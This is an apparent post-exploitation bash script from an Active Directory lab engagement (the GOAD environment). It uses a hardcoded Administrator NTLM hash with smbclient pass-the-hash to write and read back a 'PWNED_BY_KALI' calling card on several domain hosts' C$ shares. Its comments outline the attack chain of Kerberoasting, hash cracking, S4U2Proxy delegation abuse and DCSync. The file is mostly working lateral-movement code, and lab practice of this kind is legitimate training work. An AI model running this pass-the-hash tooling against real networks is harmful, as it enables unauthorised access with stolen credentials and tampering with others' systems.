#!/usr/bin/env bash
# Drop a unique calling-card to every host we have ADMIN write on. Honest
# accounting: we own the north child domain (Administrator NTLM), which
# gives us C$ on WINTERFELL + CASTELBLACK. The sevenkingdoms root DC and
# the essos hosts we have AUTH to but NOT local-admin (cross-forest user
# accounts only get user-level shares).

set -u

CARD_TMP=$(mktemp)
TS=$(date -Iseconds)
HOSTNAME_KALI=$(hostname)

cat > "$CARD_TMP" <<EOF
================================================================
  PWNED BY KALI — GOAD academic engagement
================================================================
  Drop timestamp     : ${TS}
  Attacker (Kali)    : ${HOSTNAME_KALI}
  Cred used          : north.sevenkingdoms.local\\Administrator
                       NTLM dbd13e1c4e338284ac4e9874f7de6ef4
  How obtained       : Kerberoast jon.snow -> hashcat -> S4U2Proxy
                       -> CIFS/winterfell -> DCSync -> Administrator
  Scope              : isolated VBox host-only 192.168.56.0/24
================================================================
EOF

cat "$CARD_TMP"
echo

# Hosts where we genuinely have local admin (writable C$):
TARGETS_ADMIN=(
  winterfell.north.sevenkingdoms.local
  castelblack.north.sevenkingdoms.local
)
# Hosts where we have AUTH but NOT local admin:
TARGETS_AUTHED=(
  kingslanding.sevenkingdoms.local   # sevenkingdoms forest root — different SAM
  meereen.essos.local                # essos forest DC
  braavos.essos.local                # essos member
)

echo "==================== drop card on hosts we ADMIN ===================="
for host in "${TARGETS_ADMIN[@]}"; do
  echo "[+] $host  — north Administrator PtH"
  smbclient //"$host"/C$ -U "Administrator%dbd13e1c4e338284ac4e9874f7de6ef4" --pw-nt-hash \
    -c "cd Users\\Public; put $CARD_TMP PWNED_BY_KALI.txt; exit" 2>&1 | tail -1
done

echo
echo "==================== auth-only hosts (cred works, C\$ requires local admin) ===================="
for host in "${TARGETS_AUTHED[@]}"; do
  echo "[~] $host  — attempt C\$ write expected to fail (not local admin):"
  smbclient //"$host"/C$ -U "Administrator%dbd13e1c4e338284ac4e9874f7de6ef4" --pw-nt-hash \
    -c "cd Users\\Public; put $CARD_TMP PWNED_BY_KALI.txt; exit" 2>&1 | tail -1
done

echo
echo "==================== read back from each ADMIN host ===================="
for host in "${TARGETS_ADMIN[@]}"; do
  short=${host%%.*}
  smbclient //"$host"/C$ -U "Administrator%dbd13e1c4e338284ac4e9874f7de6ef4" --pw-nt-hash \
    -c "cd Users\\Public; get PWNED_BY_KALI.txt /tmp/card_${short}.txt; exit" 2>&1 | tail -1
  echo "  [+] $host -> /tmp/card_${short}.txt  ($(wc -c </tmp/card_${short}.txt 2>/dev/null) bytes)"
  echo "      first line: $(head -1 /tmp/card_${short}.txt 2>/dev/null)"
done

rm -f "$CARD_TMP"
echo
echo "[+] Calling card present on 2/5 hosts (WINTERFELL + CASTELBLACK)."
echo "[!] KINGSLANDING / MEEREEN / BRAAVOS: we have AUTH but not local-admin"
echo "    -> writing C\$ requires cross-forest local admin (which we don't have)"
echo "    -> see findings F-22/F-30: cross-forest trust gives auth, not admin."
